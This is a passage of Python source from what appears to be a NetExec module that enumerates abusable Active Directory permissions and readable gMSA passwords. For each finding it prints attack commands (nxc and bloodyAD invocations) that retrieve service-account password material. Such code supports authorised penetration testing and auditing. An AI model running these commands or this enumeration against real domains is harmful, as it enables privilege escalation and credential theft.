                if abuse_rights:
                    if sam not in seen_targets:
                        seen_targets[sam] = set()
                    new_rights = abuse_rights - seen_targets[sam]
                    if not new_rights:
                        continue
                    seen_targets[sam].update(new_rights)
                    findings.append((sam, dn, obj_type, new_rights))

        self.context.log.debug(f"  {obj_type}: {obj_count} objects, {sd_count} with security descriptors, {len(findings)} abusable")

        displayed = []
        for sam, dn, otype, rights in findings:
            if sam.lower() == self.user.lower():
                self.context.log.debug(f"Skipping self-referential DACL entry: {sam}")
                continue
            applicable = _filter_rights(rights, otype)
            if not applicable:
                continue
            displayed.append((sam, dn, otype, applicable))
            rights_str = ", ".join(sorted(applicable))
            print(f"  {RED}{rights_str} on {otype.upper()} {sam}{RESET}")
            abuse_lines = _abuse_info(applicable, otype, sam, self.dc, self.domain, self.user, self.auth)
            for line in abuse_lines:
                print(f"    {line.strip()}")

        return displayed

    def _scan_gmsa(self, principal_sids):
        """Check if the principal can read any gMSA passwords via msDS-GroupMSAMembership."""
        findings = []
        try:
            resp = self.connection.search(
                searchFilter="(objectClass=msDS-GroupManagedServiceAccount)",
                attributes=["distinguishedName", "sAMAccountName", "msDS-GroupMSAMembership"],
            )
        except Exception as e:
            self.context.log.debug(f"Error searching for gMSA objects: {e}")
            return findings

        parsed = parse_result_attributes(resp)
        if not parsed:
            return findings

        self.context.log.info(f"Found {len(parsed)} gMSA objects, checking msDS-GroupMSAMembership...")

        na = _nxc_auth(self.user, self.auth)
        ba = _bloodyad_auth(self.domain, self.user, self.auth, self.dc)

        for entry in parsed:
            sam = entry.get("sAMAccountName", "UNKNOWN")
            dn = entry.get("distinguishedName", "UNKNOWN")
            gmsa_sd_raw = entry.get("msDS-GroupMSAMembership")
            if not gmsa_sd_raw:
                continue

            try:
                sd = ldaptypes.SR_SECURITY_DESCRIPTOR(data=gmsa_sd_raw)
            except Exception:
                continue

            try:
                dacl = sd["Dacl"]
            except (KeyError, IndexError):
                continue
            if dacl is None:
                continue

            for ace in dacl["Data"]:
                ace_type = ace["TypeName"]
                if ace_type not in ("ACCESS_ALLOWED_ACE", "ACCESS_ALLOWED_OBJECT_ACE"):
                    continue
                sid = ace["Ace"]["Sid"].formatCanonical()
                if sid in principal_sids and sid not in DEFAULT_SIDS:
                    findings.append(sam)
                    print(f"  {RED}ReadGMSAPassword on GMSA {sam}{RESET}")
                    print(f"    [ReadGMSAPassword] Can read the gMSA password of {sam}:")
                    print(f"      - nxc ldap {self.dc} {na} --gmsa")
                    print(f"      - bloodyAD {ba} get object '{sam}' --attr msDS-ManagedPassword")
                    break

        return findings

    def _check_ace_abuse(self, ace, principal_sids):
        ace_type = ace["TypeName"]

        if ace_type not in (
            "ACCESS_ALLOWED_ACE",
            "ACCESS_ALLOWED_OBJECT_ACE",
        ):
            return None

        sid = ace["Ace"]["Sid"].formatCanonical()
        if sid not in principal_sids:
            return None

        if sid in DEFAULT_SIDS:
            return None

        mask = ace["Ace"]["Mask"]["Mask"]

        if ace_type == "ACCESS_ALLOWED_ACE":
            return self._check_standard_ace(mask)
        elif ace_type == "ACCESS_ALLOWED_OBJECT_ACE":
            return self._check_object_ace(ace, mask)

        return None

    def _check_standard_ace(self, mask):
        rights = set()
        for right_name, right_val in ABUSABLE_ACCESS_MASKS.items():
            if mask & right_val:
                rights.add(right_name)
        return rights or None

    def _check_object_ace(self, ace, mask):
        rights = set()

        if ace["Ace"]["ObjectTypeLen"] != 0:
            obj_type_guid = bin_to_string(ace["Ace"]["ObjectType"]).lower()

            if obj_type_guid in IGNORED_GUIDS:
                return None

            if obj_type_guid in ABUSABLE_EXTENDED_RIGHTS:
                rights.add(ABUSABLE_EXTENDED_RIGHTS[obj_type_guid])
            else:
                guid_name = OBJECT_TYPES_GUID.get(obj_type_guid, obj_type_guid)
                dangerous_masks = {
                    "GenericAll": 0x10000000,
                    "GenericWrite": 0x40000000,
                    "WriteOwner": 0x00080000,
                    "WriteDACL": 0x00040000,
                    "WriteProperties": 0x00000020,
                    "Self": 0x00000008,
                }
                for right_name, right_val in dangerous_masks.items():
                    if mask & right_val:
                        rights.add(right_name)
        else:
            for right_name, right_val in ABUSABLE_ACCESS_MASKS.items():
                if mask & right_val:
                    rights.add(right_name)

        return rights or None

    def _resolve_sid(self, sid):
        if sid in WELL_KNOWN_SIDS:
            return WELL_KNOWN_SIDS[sid]
        try:
            resp = self.connection.search(
                searchFilter=f"(objectSid={sid})",
                attributes=["sAMAccountName"],
            )
            parsed = parse_result_attributes(resp)
            if parsed and "sAMAccountName" in parsed[0]:
                return parsed[0]["sAMAccountName"]
        except Exception:
            pass
        return sid
